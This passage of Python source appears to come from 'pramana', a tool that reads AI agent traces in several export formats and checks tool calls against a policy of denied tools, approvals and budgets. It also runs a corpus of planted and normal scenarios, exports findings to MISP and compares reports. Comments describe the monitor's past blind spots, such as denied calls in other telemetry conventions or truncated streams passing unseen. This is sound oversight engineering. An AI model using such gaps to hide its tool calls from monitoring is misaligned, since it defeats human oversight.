        return spans
    for resource_span in as_list(doc.get("resourceSpans")):
        if not isinstance(resource_span, dict):
            continue
        resource = _otel_attributes((resource_span.get("resource") or {}).get("attributes"))
        for scope_span in as_list(resource_span.get("scopeSpans")):
            if not isinstance(scope_span, dict):
                continue
            for span in as_list(scope_span.get("spans")):
                spans.append((resource, span))
    return spans


def otel_to_events(doc) -> list:
    """Turn an OTLP export into pramana evidence.

    A span that names a tool (gen_ai.tool.name, or an execute_tool span) becomes
    a tool_call. A span carrying pramana.approval becomes an approval for that
    tool, recorded before the call so the call it sits on is covered. Anything
    else becomes a message, so it counts in the evidence without being checked
    as a tool call.
    """
    events = []
    ordered = sorted(_otel_spans(doc), key=lambda pair: str(pair[1].get("startTimeUnixNano") or ""))
    for resource, span in ordered:
        attributes = dict(resource)
        attributes.update(_otel_attributes(span.get("attributes")))
        agent = str(attributes.get("gen_ai.agent.name") or attributes.get("service.name") or "default")
        operation = str(attributes.get("gen_ai.operation.name") or "")
        name = str(span.get("name") or "")
        # The tool name, read from the conventions that write one. gen_ai is OTel's own; OpenInference
        # writes tool.name and marks the span openinference.span.kind=TOOL; Traceloop writes
        # traceloop.entity.name and marks it traceloop.span.kind=tool, with the tool's name as the
        # span's own name. Reading only gen_ai meant a denied call exported by either of the other two
        # arrived as a message: measured 2026-12-31, an OpenInference span naming the denied tool
        # email gave "within-policy, 0 violations" and exit 0, and a Traceloop one did the same.
        tool = ""
        for key in OTEL_TOOL_NAME_KEYS:
            if attributes.get(key):
                tool = str(attributes[key]).strip()
                break
        if not tool and name.startswith(OTEL_TOOL):
            tool = name[len(OTEL_TOOL):].strip()
        if not tool:
            for key in OTEL_SPAN_KIND_KEYS:
                if str(attributes.get(key) or "").strip().lower() in OTEL_TOOL_KINDS:
                    # these conventions put the tool's name in the span name
                    tool = name.strip()
                    break
        stamp = ""
        raw_ts = span.get("startTimeUnixNano")
        if raw_ts:
            try:
                stamp = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(int(str(raw_ts)) / 1e9))
            except (TypeError, ValueError):
                stamp = ""
        approval = attributes.get("pramana.approval")
        if approval:
            # the attribute marks the span as approved. The tool it approves is the
            # span's own tool; the attribute's value is only a tool name when it is
            # a string. Reading the value as the name turned "pramana.approval:
            # true" into an approval of the tool "True", which matched nothing, so
            # an approved write was reported as an unapproved one.
            named = approval if isinstance(approval, str) and approval.strip() else ""
            approved_tool = named or tool
            if approved_tool:
                events.append({"type": "approval", "agent": agent, "role": "user", "tool": approved_tool,
                               "ts": stamp, "text": f"approved {approved_tool}"})
        if tool:
            arguments = attributes.get("gen_ai.tool.call.arguments")
            if isinstance(arguments, str):
                try:
                    arguments = json.loads(arguments)
                except json.JSONDecodeError:
                    pass
            event = {"type": "tool_call", "agent": agent, "tool": tool, "ts": stamp}
            if isinstance(arguments, dict):
                event["args"] = arguments
            elif arguments:
                event["args"] = {"arguments": arguments}
            result = attributes.get("gen_ai.tool.call.result")
            if result is not None:
                event["result"] = result
            events.append(event)
        elif operation != OTEL_TOOL:
            events.append({"type": "message", "agent": agent, "ts": stamp, "text": name or operation})
    return events


def openai_to_events(doc) -> list:
    """Turn a chat-completions style log into pramana evidence.

    One message per line (or a JSON array, or an object holding "messages").
    An assistant message with tool_calls becomes one tool_call per call, with
    the matching tool message's content as its result. A message carrying
    {"approval": {"tool": ...}} becomes an approval for that tool: chat logs have
    no approval concept, so that field is pramana's own convention.
    """
    if isinstance(doc, dict):
        messages = doc.get("messages") if isinstance(doc.get("messages"), list) else [doc]
    elif isinstance(doc, list):
        messages = doc
    else:
        return []
    results = {}
    # a `role: function` message answers a legacy `function_call` by name, not by id
    legacy_results = {}
    conversation_agent = ""
    for message in messages:
        if not isinstance(message, dict):
            continue
        if message.get("role") == "tool" and message.get("tool_call_id"):
            results[str(message["tool_call_id"])] = message.get("content")
        if message.get("role") == "function" and message.get("name"):
            legacy_results[str(message["name"])] = message.get("content")
        if not conversation_agent and (message.get("agent") or message.get("agent_name")):
            conversation_agent = str(message.get("agent") or message.get("agent_name"))
    events = []
    for message in messages:
        if not isinstance(message, dict):
            continue
        # a user approval message rarely names an agent; it belongs to the agent
        # whose conversation this log is
        agent = str(message.get("agent") or message.get("agent_name") or message.get("name")
                    or conversation_agent or "default")
        stamp = str(message.get("ts") or message.get("timestamp") or "")
        approval = message.get("approval")
        if isinstance(approval, dict) and approval.get("tool"):
            events.append({"type": "approval", "agent": agent, "role": "user", "tool": str(approval["tool"]),
                           "ts": stamp, "text": f"approved {approval['tool']}"})
        # the pre-tools API shape: one call per message, under `function_call`, with the result in
        # the following `role: function` message. A log written before `tool_calls` existed carried
        # its calls here, and `ingest` reported "no tool calls found in the input" for a file full
        # of them.
        legacy = message.get("function_call")
        if isinstance(legacy, dict):
            calls = [{"function": legacy, "id": message.get("tool_call_id") or legacy.get("id")}]
        else:
            calls = as_list(message.get("tool_calls"))
        if isinstance(legacy, dict) and message.get("role") == "function":
            # a function message carries a result, not a call: it is matched to the call by name
            calls = []
        for call in calls:
            if not isinstance(call, dict):
                continue
            function = call.get("function") if isinstance(call.get("function"), dict) else {}
            tool = str(function.get("name") or call.get("name") or "")
            if not tool:
                continue
            arguments = function.get("arguments", call.get("arguments"))
            if isinstance(arguments, str):
                try:
                    arguments = json.loads(arguments)
                except json.JSONDecodeError:
                    pass
            event = {"type": "tool_call", "agent": agent, "tool": tool, "ts": stamp}
            if isinstance(arguments, dict):
                event["args"] = arguments
            elif arguments:
                event["args"] = {"arguments": arguments}
            result = results.get(str(call.get("id") or ""))
            if result is None and isinstance(legacy, dict):
                result = legacy_results.get(tool)
            if result is not None:
                event["result"] = result
            events.append(event)
    return events


def ingest_openai(text: str):
    """Read a chat-completions log and return evidence events.

    A JSON array or object is read as one conversation; a JSONL file is read as
    the messages of one conversation, in order. One conversation per file.
    """
    try:
        return openai_to_events(json.loads(text))
    except json.JSONDecodeError:
        pass
    messages = []
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        messages.append(json.loads(line))
    return openai_to_events(messages)


def ingest_otel(text: str):
    """Read an OTLP JSON export, or a JSONL file of them, and return evidence events."""
    documents = []
    try:
        documents.append(json.loads(text))
    except json.JSONDecodeError:
        for line in text.splitlines():
            line = line.strip()
            if not line:
                continue
            documents.append(json.loads(line))
    events = []
    for doc in documents:
        events.extend(otel_to_events(doc))
    return events


def _export_records(text: str):
    """Every record a document holds: one JSON value, a list of them, or JSONL."""
    try:
        doc = json.loads(text)
    except json.JSONDecodeError:
        records = []
        for line in text.splitlines():
            line = line.strip()
            if line:
                records.append(json.loads(line))
        return records
    return doc if isinstance(doc, list) else [doc]


def ingest_langsmith(text: str, notes=None, state=None):
    """Read a LangSmith export: one run, the query API's `runs` or `items` envelope, or JSONL of runs.

    A run's own fields say what it is: `run_type` is `tool` for a tool invocation, `name` is the
    tool's name, `inputs` is what the tool was called with, and `start_time` is when. Runs of the
    other types - `llm`, `chain`, `retriever`, `embedding`, `prompt`, `parser` - are not evidence
    this tool models, and they are counted and named rather than dropped: a file of 400 runs that
    holds three tool calls must not read as a file of three records.

    A run names no agent, so the trace it belongs to is the scope: `trace_id` groups the runs of one
    agent run, which is what an approval and a budget are per. A file of two traces is two scopes,
    not one agent that called 40 tools.

    One run is one call, and a run's `id` is what says so. An export paged twice, or two files
    holding the same run, or a document carrying both envelopes, must not count one call twice: a
    doubled call is a wrong denominator for every budget in the policy. `state` carries the ids
    already counted, so the same run in a second file is counted once and named.
    """
    events, unmodelled, unclassified = [], {}, {}
    # `state or {}` was the bug that made this look right and do nothing: an empty dict is falsy,
    # so every file got a fresh set and one run in two files counted twice
    if state is None:
        state = {}
    seen = state.setdefault("langsmith_runs", set())
    duplicates = 0
    for record in _export_records(text):
        runs = record
        if isinstance(record, dict):
            for key in ("runs", "items"):
                if isinstance(record.get(key), list):
                    runs = record[key]
                    break
            else:
                runs = [record]
        if not isinstance(runs, list):
            runs = [runs]
        for run in runs:
            if not isinstance(run, dict):
                unclassified["not a run"] = unclassified.get("not a run", 0) + 1
                continue
            kind = str(run.get("run_type") or "").strip().lower()
            if kind != "tool":
                # a run of a documented type is classified, not skipped: the export said what it
                # was and the reader read it. A type outside the enum, or none, is a record this
                # reader could not classify, and that is what makes a read partial.
                bucket = unmodelled if kind in LANGSMITH_RUN_TYPES else unclassified
                key = kind or "no run_type"
                bucket[key] = bucket.get(key, 0) + 1
                continue
            run_id = run.get("id")
            if isinstance(run_id, str) and run_id:
                if run_id in seen:
                    duplicates += 1
                    continue
                seen.add(run_id)
            event = {"type": "tool_call",
                     "agent": str(run.get("trace_id") or "default"),
                     "tool": str(run.get("name") or "")}
            if isinstance(run.get("start_time"), str):
                event["ts"] = run["start_time"]
            inputs = run.get("inputs")
            if isinstance(inputs, dict):
                event["args"] = inputs
            elif inputs not in (None, ""):
                event["args"] = {"input": inputs}
            events.append(event)
    if notes is not None and duplicates:
        notes.append({"format": "langsmith", "duplicates": duplicates,
                      "detail": f"{duplicates} run(s) with an id already counted were counted once: "
                                f"an export paged twice, or the same run in two files, is one call"})
    if notes is not None and unmodelled:
        notes.append({"format": "langsmith",
                      "detail": "runs of types this tool does not read as evidence: " + ", ".join(
                          f"{name} {count}" for name, count in sorted(unmodelled.items())),
                      "counts": unmodelled})
    if notes is not None and unclassified:
        notes.append({"format": "langsmith", "unclassified": unclassified,
                      "detail": "runs this reader could not classify: " + ", ".join(
                          f"{name} {count}" for name, count in sorted(unclassified.items())) +
                                " (the documented run types are " + ", ".join(sorted(LANGSMITH_RUN_TYPES)) + ")"})
    return events


# The events a stream emits about one tool call. They are four views of one call, not four calls:
# `on_tool_start` carries the input, `on_tool_end` the output, `on_tool_error` the exception, and
# `on_tool_stream` a chunk of the result. The call is the `run_id` they share.
LANGCHAIN_TOOL_EVENTS = {"on_tool_start", "on_tool_end", "on_tool_error", "on_tool_stream"}
LANGCHAIN_EVENT_RE = re.compile(r"^on_[a-z0-9_]+_(start|stream|end|error)$")


def ingest_langchain(text: str, notes=None, state=None):
    """Read a LangChain `astream_events` stream: one tool call per `run_id`, not per event.

    The documented schema is `event`, `name`, `run_id`, `parent_ids`, `tags`, `metadata`, `data`.
    A tool call is every event of that run: `on_tool_start` (the input is in `data.input`),
    `on_tool_end`, `on_tool_error` and `on_tool_stream`. Counting starts alone made a call depend on
    an event that a truncated stream, or a filter that dropped starts, can leave out - an
    `on_tool_end` or `on_tool_error` with no start read as no call at all, and a denied tool passed
    unseen. Counting events made one call read as up to four, which is a wrong denominator for every
    budget. The `run_id` is what both faults get right.

    An event carries no agent of its own, and none is invented: a made-up agent on a finding is
    worse than a default one. Events of other runnable types are counted and named, not dropped.
    """
    calls, order, unmodelled, folded, unclassified = {}, [], {}, {}, {}
    for record in _export_records(text):
        if not isinstance(record, dict):
            unmodelled["not an event"] = unmodelled.get("not an event", 0) + 1
            continue
        kind = str(record.get("event") or "")
        if kind not in LANGCHAIN_TOOL_EVENTS:
            # `on_[runnable]_(start|stream|end|error)` is the documented shape; anything else is a
            # record this reader could not classify, and that is what makes a read partial
            bucket = unmodelled if LANGCHAIN_EVENT_RE.match(kind) else unclassified
            key = kind or "no event"
            bucket[key] = bucket.get(key, 0) + 1
            continue
        run_id = record.get("run_id")
        key = str(run_id) if run_id not in (None, "") else "event-%d" % len(order)
        call = calls.get(key)
        if call is None:
            call = {"tool": "", "args": None, "first": kind}
            calls[key] = call
            order.append(key)
        else:
            folded[kind] = folded.get(kind, 0) + 1
        if not call["tool"]:
            call["tool"] = str(record.get("name") or "")
        data = record.get("data")
        payload = data.get("input") if isinstance(data, dict) else None
        if call["args"] is None and payload not in (None, ""):
            call["args"] = payload
    events = []
    for key in order:
        call = calls[key]
        event = {"type": "tool_call", "tool": call["tool"]}
        if isinstance(call["args"], dict):
            event["args"] = call["args"]
        elif call["args"] not in (None, ""):
            event["args"] = {"input": call["args"]}
        events.append(event)
    if notes is not None and folded:
        notes.append({"format": "langchain", "folded": folded,
                      "detail": "tool events folded into their call by run_id: " + ", ".join(
                          f"{name} {count}" for name, count in sorted(folded.items()))})
    if notes is not None and unmodelled:
        notes.append({"format": "langchain",
                      "detail": "events of other runnable types, not tool calls: " + ", ".join(
                          f"{name} {count}" for name, count in sorted(unmodelled.items())),
                      "counts": unmodelled})
    if notes is not None and unclassified:
        notes.append({"format": "langchain", "unclassified": unclassified,
                      "detail": "records this reader could not classify: " + ", ".join(
                          f"{name} {count}" for name, count in sorted(unclassified.items())) +
                                " (a stream event is on_[runnable]_(start|stream|end|error))"})
    return events


# Where an export keeps the name of the tool a span called, and how it says the span is a tool call.
OTEL_TOOL_NAME_KEYS = ("gen_ai.tool.name", "tool.name", "ai.tool.name")
OTEL_SPAN_KIND_KEYS = ("openinference.span.kind", "traceloop.span.kind", "llm.span.kind")
OTEL_TOOL_KINDS = {"tool", "tool_call", "function", "function_call"}

OTEL_DOC_KEYS = {"resourceSpans", "resource_spans", "scopeSpans", "scope_spans", "instrumentationLibrarySpans"}
OPENAI_RECORD_KEYS = {"choices", "role", "tool_calls", "function_call", "messages"}
EVIDENCE_TYPES = {"tool_call", "approval", "message"}
# The words a trace uses for a call. A record naming one of these is a tool call whatever else it
# carries, and a tool name it states is the name the checks must compare against the policy.
TOOL_CALL_WORDS = {"tool_call", "function_call", "tool_use", "call", "invoke", "tool_invocation"}
# The keys a record may hold its call's arguments under, one per SDK that writes traces.
ARGUMENT_KEYS = ("args", "arguments", "input", "tool_input", "params", "parameters", "input_json")


def _first_record(text: str):
    """The first JSON record in a file, whether it holds one document or JSONL."""
    stripped = (text or "").strip()
    if not stripped:
        return None
    try:
        doc = json.loads(stripped)
    except json.JSONDecodeError:
        doc = None
        for line in stripped.splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                doc = json.loads(line)
            except json.JSONDecodeError:
                continue
            break
    if isinstance(doc, list):
        return doc[0] if doc else None
    return doc


LANGSMITH_RUN_KEYS = ("runs", "items")

# The run types the format documents. A run of one of these is classified; a run whose type is
# outside the enum, or that names none, is a record this reader could not classify.
LANGSMITH_RUN_TYPES = {"chain", "llm", "tool", "retriever", "embedding", "prompt", "parser"}


def _first_run(record):
    """The first run in a LangSmith document, whether it is one run or an envelope of them."""
    if not isinstance(record, dict):
        return None
    for key in LANGSMITH_RUN_KEYS:
        value = record.get(key)
        if isinstance(value, list) and value and isinstance(value[0], dict):
            return value[0]
    return record


def looks_like_langsmith(record) -> bool:
    """A LangSmith run: it says `run_type`, or it names itself and says when it started."""
    run = _first_run(record)
    if not isinstance(run, dict):
        return False
    if str(run.get("run_type") or "").strip():
        return True
    return "name" in run and "start_time" in run and "inputs" in run


def looks_like_langchain(record) -> bool:
    """One event of a LangChain `astream_events` stream: `event` is `on_[runnable]_(start|...)`."""
    return isinstance(record, dict) and str(record.get("event") or "").startswith("on_")


def detect_format(text: str) -> str:
    """Which export a session file holds, read off the shape of its first record."""
    record = _first_record(text)
    if not isinstance(record, dict):
        return ""
    if any(key in record for key in OTEL_DOC_KEYS):
        return "otel"
    # before the generic shapes below: a run and an event both carry `name`, and an event's `data`
    # is not the `args` an evidence record would spell, so neither is read as anything else
    if looks_like_langsmith(record):
        return "langsmith"
    if looks_like_langchain(record):
        return "langchain"
    # Evidence first, before the chat-completions shape: pramana's own approval
    # event carries `role`, so an evidence file read as a chat log finds nothing
    # and reports a clean verdict over zero events.
    if str(record.get("type") or "").lower() in EVIDENCE_TYPES:
        return "evidence"
    if any(key in record for key in OPENAI_RECORD_KEYS):
        return "openai"
    if "tool" in record:
        return "evidence"
    return ""


def unwrap_records(text: str):
    """A wrapper object's records, as text the readers can take; or (None, "").

    Exports arrive wrapped: `{"events": [...]}`, `{"records": [...]}`. Measured before this: such a
    file was refused with "no tool calls found in the input", which reads as "your export is empty"
    when the truth is that the records were one key down. Only a document this tool could not
    identify is unwrapped, and only when it holds exactly one key whose value is a non-empty list of
    objects - a document that already reads as an export is never guessed at, and neither is one
    whose top level carries several things, because which of them is the evidence would be a choice
    this tool made rather than a fact about the file.
    """
    try:
        doc = json.loads(text)
    except (ValueError, TypeError):
        return None, ""
    if not isinstance(doc, dict) or len(doc) != 1:
        return None, ""
    key, value = next(iter(doc.items()))
    if not isinstance(value, list) or not value or not all(isinstance(item, dict) for item in value):
        return None, ""
    return json.dumps(value), str(key)


def ambiguous_session_names(files) -> str:
    """A sentence when two files in one directory differ only in the case of their names, or "".

    `.jsonl` and `.JSONL` are the same extension, and on a case-insensitive filesystem they cannot
    both exist - so a directory holding both was assembled somewhere that could tell them apart,
    or by two tools that spell the same trace differently. Reading both would count one trace twice
    and order the events by a listing nobody chose; reading one and not the other would be a
    selection made by the filesystem. Neither is a verdict about the evidence, so the directory is
    refused with both names in the sentence.
    """
    seen = {}
    for full in files:
        # the directory is part of the identity: a/t.jsonl and b/t.jsonl are two files in two
        # places, and only names that share a directory can be the same trace spelled twice
        key = (os.path.dirname(full), os.path.basename(full).lower())
        seen.setdefault(key, []).append(full)
    for key, group in sorted(seen.items()):
        if len(group) > 1:
            names = " and ".join(sorted(os.path.basename(f) for f in group))
            return ("%s differ only in the case of their names, and this tool cannot tell which one "
                    "you meant: reading both would count one trace twice and reading one would be a "
                    "choice the filesystem made. Keep one, or move them into separate directories"
                    % names)
    return ""


def is_session_file(name: str) -> bool:
    """Whether a file name is one this tool reads: .json or .jsonl, in any case.

    The extension is a spelling, and a spelling is not a fact about the evidence. A directory
    holding `TRACE.JSONL` - an export from a tool that upper-cases its file names, or a file that
    came off a case-insensitive filesystem where the name was typed in capitals - was refused as
    "holds no .json or .jsonl file", which is the tool declining to read a trace it can read.
    """
    return name.lower().endswith((".json", ".jsonl"))


def session_files(path: str, duplicates: list | None = None,
                  not_regular: list | None = None) -> list:
    """Every session file under a path, in a fixed order, each one once.

    The order decides the event indexes in the report, so it is sorted here and
    not left to the filesystem: the same directory has to hash the same way on
    every machine.

    One file listed twice is one piece of evidence. A directory holding a symlink to a trace,
    or a hard link to it, was read twice: the same bytes counted as two events, so one denied
    call reported as two and a clean run as a busier one. Identity is the device and inode a
    name resolves to, which covers a symlink and a hard link alike; `realpath` would catch only
    the first. A path that is one file is never deduplicated against anything - there is
    nothing to compare it with, and refusing to read the file someone named would be worse.

    Only regular files are read. A named pipe called `trace.jsonl` made the whole run wait for a
    writer that was never going to come: no output, no error, no exit - a tool that hangs is worse
    than one that refuses, because a pipeline waits on it forever. A socket or a device node is
    the same hazard, so the test is "is this a regular file", not "is this a pipe".
    """
    if not os.path.isdir(path):
        return [path]
    files, seen = [], {}
    for root, dirs, names in os.walk(path):
        dirs.sort()
        for name in sorted(names):
            if not is_session_file(name):
                continue
            full = os.path.join(root, name)
            try:
                stat = os.stat(full)
                identity = (stat.st_dev, stat.st_ino)
                if not stat_module.S_ISREG(stat.st_mode):
                    if not_regular is not None:
                        not_regular.append(full)
                    continue
            except OSError:
                identity = None  # unreadable now, and read_evidence_bytes will say so
            if identity is not None and identity in seen:
                if duplicates is not None:
                    duplicates.append((seen[identity], full))
                continue
            if identity is not None:
                seen[identity] = full
            files.append(full)
    return files


def ingest_path(path: str, fmt: str = "auto", text_for_stdin=None):
    """Turn one session file, or a directory of them, into one evidence stream.

    Returns (events, per_file, skipped). A file that cannot be read, cannot be
    identified or does not parse is reported in `skipped`, never dropped
    quietly: a session file that vanishes turns a broken export into a clean
    verdict, which is the one failure this tool exists to prevent.
    """
    events, per_file, skipped = [], [], []
    if text_for_stdin is not None:
        # `-` is stdin for every command that reads evidence, and `ingest` is one of them: piping
        # an export into it is how a stranger converts one without leaving a file behind. The text
        # goes through the same converters a file does; only the label differs.
        directory = False
        candidates = ["-"]
        duplicates, not_regular = [], []
    else:
        directory = os.path.isdir(path)
        duplicates, not_regular = [], []
        candidates = session_files(path, duplicates, not_regular)
    for odd in not_regular:
        skipped.append({"file": odd, "reason": "not a regular file: reading a named pipe or a device "
                                               "waits for a writer that may never come"})
    for kept, again in duplicates:
        # the same bytes under two names: counted once, and said out loud, because a folder
        # that reads as two events from one is a report a team cannot reason about
        skipped.append({"file": again, "reason": f"the same file as {kept}, listed twice: read once"})
    ambiguous = ambiguous_session_names(candidates)
    if ambiguous:
        raise ValueError(ambiguous)
    # what one file has already counted and the next must not: a run's id is the same run, whether
    # it arrives in a second page or a second file
    state = {}
    for full in candidates:
        if text_for_stdin is not None:
            label = "stdin"
        else:
            label = os.path.relpath(full, path) if directory else os.path.basename(full)
        try:
            text = text_for_stdin if text_for_stdin is not None else read_evidence(full)
        except OSError as exc:
            skipped.append({"file": label, "reason": f"unreadable: {exc.strerror or exc}"})
            continue
        notes = []
        line_errors = []
        if looks_like_a_report(text):
            # `verify` names a report in the evidence path and reads no events from it. `ingest`
            # used to turn one into a tool call named "pramana 1.7.7", which is worse: the
            # invented call is written into the evidence the next command reads.
            skipped.append({"file": label, "reason": "a pramana report, not evidence"})
            continue
        wrapped_key = ""
        if not detect_format(text):
            inner, wrapped_key = unwrap_records(text)
            if inner is not None:
                text = inner
        chosen = fmt if fmt in ("otel", "openai", "langsmith", "langchain") else detect_format(text)
        if chosen:
            try:
                if chosen == "otel":
                    found = ingest_otel(text)
                elif chosen == "openai":
                    found = ingest_openai(text)
                elif chosen == "langsmith":
                    found = ingest_langsmith(text, notes, state)
                elif chosen == "langchain":
                    found = ingest_langchain(text, notes)
                else:
                    found = parse_trace_text(text, errors=line_errors)
            except json.JSONDecodeError as exc:
                skipped.append({"file": label, "reason": f"not {chosen} JSON or JSONL: {exc.msg} (line {exc.lineno})"})
                continue
        else:
            found, chosen, failure, parsed_any = None, "", "not JSON", False
            evidence_errors = []
            for candidate in ("otel", "openai", "langsmith", "langchain", "evidence"):
                parse_errors = []
                # A reader tried here is a guess, and its complaints are about a shape the file may
                # not be: an OpenAI Responses export read as evidence produced "runs this reader
                # could not classify: no run_type 2" from the LangChain reader, on a file that was
                # read completely and held two tool calls. The notes a guess makes are kept only if
                # that guess is the one that read the file.
                scratch = []
                try:
                    if candidate == "otel":
                        got = ingest_otel(text)
                    elif candidate == "openai":
                        got = ingest_openai(text)
                    elif candidate == "langsmith":
                        got = ingest_langsmith(text, scratch, state)
                    elif candidate == "langchain":
                        got = ingest_langchain(text, scratch)
                    else:
                        got = parse_trace_text(text, errors=parse_errors)
                except json.JSONDecodeError as exc:
                    failure = f"not JSON: {exc.msg} (line {exc.lineno})"
                    continue
                if candidate == "evidence" and parse_errors and not got:
                    first = parse_errors[0]
                    failure = f"not JSON: {first['error']} (line {first['line']})"
                    evidence_errors = parse_errors
                    continue
                parsed_any = True
                found, chosen = got, candidate
                if notes is not None:
                    notes.extend(scratch)
                line_errors.extend(parse_errors)
                if got:
                    break
            if not parsed_any:
                skipped.append({"file": label, "reason": failure})
                continue
            if not found and evidence_errors:
                # A converter answered without raising and produced nothing, so the file was
                # recorded as "read as openai, held no tool calls" - which reads as an empty
                # export when the truth is that no reader recognised a single record in it.
                first = evidence_errors[0]
                skipped.append({"file": label,
                                "reason": f"no record in it was readable as evidence: line "
                                          f"{first['line']}: {first['error']}"})
                continue
        # the source file travels with every event, so an approval in one
        # session cannot cover a call in another once they are merged
        for event in found:
            event["source"] = label
        entry = {"file": label,
                 "format": chosen + (" in " + wrapped_key if wrapped_key else ""),
                 "events": len(found)}
        for error in line_errors:
            # A record that did not parse is a record this conversion dropped. The evidence written
            # from the rest reads downstream as complete, because the broken line is simply not in
            # it - so the only place the fact can survive is here, said out loud.
            print(f"warning: {label} line {error.get('line', 0)}: {error.get('error', '')}", file=sys.stderr)
        if line_errors:
            entry["dropped"] = len(line_errors)
        for note in notes:
            # what the reader could not model, folded or counted once, is named rather than dropped:
            # a file of 400 runs that holds three tool calls must not read as a file of three records
            print(f"warning: {label}: {note['detail']}", file=sys.stderr)
            if "counts" in note:
                entry["not_modelled"] = note["counts"]
            if "duplicates" in note:
                entry["duplicate_runs"] = note["duplicates"]
            if "folded" in note:
                entry["folded_events"] = note["folded"]
        # A call that carries no arguments cannot be checked for a path or a domain, and a guard
        # that examined nothing must not read as a pass: the reader says how many calls those
        # checks could not see, per file, instead of letting a policy's path clause look enforced.
        no_arguments = sum(1 for event in found
                           if event.get("type") == "tool_call" and not event.get("args"))
        if no_arguments:
            print(f"warning: {label}: {no_arguments} of {len(found)} tool call(s) carry no arguments, "
                  f"so a path or domain check cannot fire on them: only the tool-name, approval and "
                  f"budget checks can", file=sys.stderr)
            entry["no_arguments"] = no_arguments
        per_file.append(entry)
        events.extend(found)
    return events, per_file, skipped


# ---------------------------------------------------------------------------
# Scenarios (labelled corpus)
# ---------------------------------------------------------------------------


def run_scenarios(root: str) -> dict:
    """Run every labelled scenario: planted ones must be caught, normal ones must not."""
    policy_path = os.path.join(root, "policy.json")
    policy = load_policy(policy_path)
    results = {"planted": [], "normal": [], "policy": os.path.basename(policy_path)}
    for kind, folder in (("planted", "planted"), ("normal", "normal")):
        directory = os.path.join(root, folder)
        if not os.path.isdir(directory):
            continue
        for name in sorted(os.listdir(directory)):
            if not name.endswith(".jsonl"):
                continue
            _files, events, errors = load_evidence(os.path.join(directory, name))
            violations = verify(policy, events)
            expected = None
            if kind == "planted":
                expected = name.split("__")[0].upper().replace("PRM_", "PRM-")
            found = sorted({v["check"] for v in violations})
            # A normal scenario that holds no events is not a clean one: nothing was checked, and
            # counting it as clean inflates the false-positive figure with a file that measured
            # nothing. The same reason verify refuses an empty trace.
            ok = (not violations and not errors and bool(events)) if kind == "normal" else (expected in found)
            results[kind].append(
                {"scenario": name, "expected": expected, "found": found, "violations": len(violations),
                 "events": len(events), "parse_errors": len(errors), "pass": ok}
            )
    planted = results["planted"]
    normal = results["normal"]
    results["summary"] = {
        "planted": len(planted),
        "caught": sum(1 for p in planted if p["pass"]),
        "recall_pct": round(100.0 * sum(1 for p in planted if p["pass"]) / len(planted), 1) if planted else 0.0,
        "normal": len(normal),
        "clean": sum(1 for n in normal if n["pass"]),
        "false_positive_pct": round(100.0 * (len(normal) - sum(1 for n in normal if n["pass"])) / len(normal), 1) if normal else 0.0,
    }
    return results


# ---------------------------------------------------------------------------
# MISP export
# ---------------------------------------------------------------------------


# How many findings an export carries. Both exports are machine records read by another tool, and
# neither is allowed to be silent about what it left out: a MISP event whose info line said "200
# violations" for a report holding 500 was not incomplete, it was wrong about the count, and a
# SARIF run carrying 200 results said nothing at all about the rest.
EXPORT_LIMIT = 200

# How many findings the text verdict prints. The same question as EXPORT_LIMIT, answered for a
# terminal and a CI log: enough to start triage, bounded so the verdict stays in the log.
TEXT_FINDINGS = 200


def export_note(report: dict, shown: int) -> str:
    """The sentence an export carries when it holds only part of the report."""
    total = len(report.get("violations") or [])
    if shown >= total:
        return ""
    return (f"{shown} of {total} findings are in this export: the first {shown}, in report order. "
            f"The report JSON has all {total}, and report_sha256 {report.get('report_sha256')} "
            f"names it.")


def to_misp(policy: dict, report: dict) -> dict:
    attributes = []
    findings = report["violations"]
    for v in findings[:EXPORT_LIMIT]:
        known = CHECKS.get(v.get("check"), {})
        attributes.append(
            {
                "type": "text",
                "category": "External analysis",
                "to_ids": False,
                "distribution": "0",
                "comment": f"{v.get('check')} {v.get('title') or known.get('title', '')}",
                "value": f"{policy.get('id')} | {v.get('check')} | {v.get('severity') or known.get('severity', '')} "
                         f"| event {v.get('event')} | {v.get('tool') or '-'}",
            }
        )
    note = export_note(report, min(len(attributes), EXPORT_LIMIT))
    if note:
        attributes.append(
            {
                "type": "text",
                "category": "External analysis",
                "to_ids": False,
                "distribution": "0",
                "comment": "pramana: findings this export does not hold",
                "value": note,
            }
        )
    return {
        "Event": {
            "info": f"pramana policy drift for {policy.get('id')} ({len(findings)} violations)",
            "distribution": "0",
            "threat_level_id": "2",
            "analysis": "2",
            "published": False,
            "Attribute": attributes,
            "Tag": [{"name": "pramana:policy-drift"}],
            "Object": [],
        }
    }


# ---------------------------------------------------------------------------
# Comparing two reports of the same agent
# ---------------------------------------------------------------------------


def _violation_key(v):
    return (v.get("check"), v.get("agent"), v.get("tool"), v.get("detail"))


def diff_reports(old: dict, new: dict) -> dict:
    """What changed between two runs of the same agent over the same policy."""
    old_counts = {}
    for v in old.get("violations", []):
        old_counts[_violation_key(v)] = old_counts.get(_violation_key(v), 0) + 1
    new_counts = {}
    for v in new.get("violations", []):
        new_counts[_violation_key(v)] = new_counts.get(_violation_key(v), 0) + 1
    added = []
    cleared = []
    for key, count in new_counts.items():
        before = old_counts.get(key, 0)
        if count > before:
            added.append({"check": key[0], "agent": key[1], "tool": key[2], "detail": key[3], "count": count - before})
    for key, count in old_counts.items():
        after = new_counts.get(key, 0)
        if count > after:
            cleared.append({"check": key[0], "agent": key[1], "tool": key[2], "detail": key[3], "count": count - after})
    added.sort(key=lambda v: (str(v["check"]), str(v["agent"]), str(v["detail"])))
    cleared.sort(key=lambda v: (str(v["check"]), str(v["agent"]), str(v["detail"])))
    # Two reports from different builds are not two measurements of the same thing:
    # the checks themselves may have changed, so a difference between them may say
    # nothing about the agent. The report carries the build, so say it out loud.
    old_tool = str(old.get("tool") or "")
    new_tool = str(new.get("tool") or "")
    old_policy = old.get("policy") or {}
    new_policy = new.get("policy") or {}
    old_sha = str(old_policy.get("sha256") or "")
    new_sha = str(new_policy.get("sha256") or "")
    return {
        "tool": {"old": old_tool, "new": new_tool, "differs": bool(old_tool and new_tool and old_tool != new_tool)},
        # Two reports made under different policies are not two measurements of the same
        # declaration either: a finding can appear or vanish because the policy moved, and
        # a baseline from another policy excuses nothing. The report carries the policy, so
        # the comparison names it the way it names the build.
        "policy": {"old": {"id": old_policy.get("id"), "sha256": old_sha or None},
                   "new": {"id": new_policy.get("id"), "sha256": new_sha or None},
                   "differs": bool(old_sha and new_sha and old_sha != new_sha)},
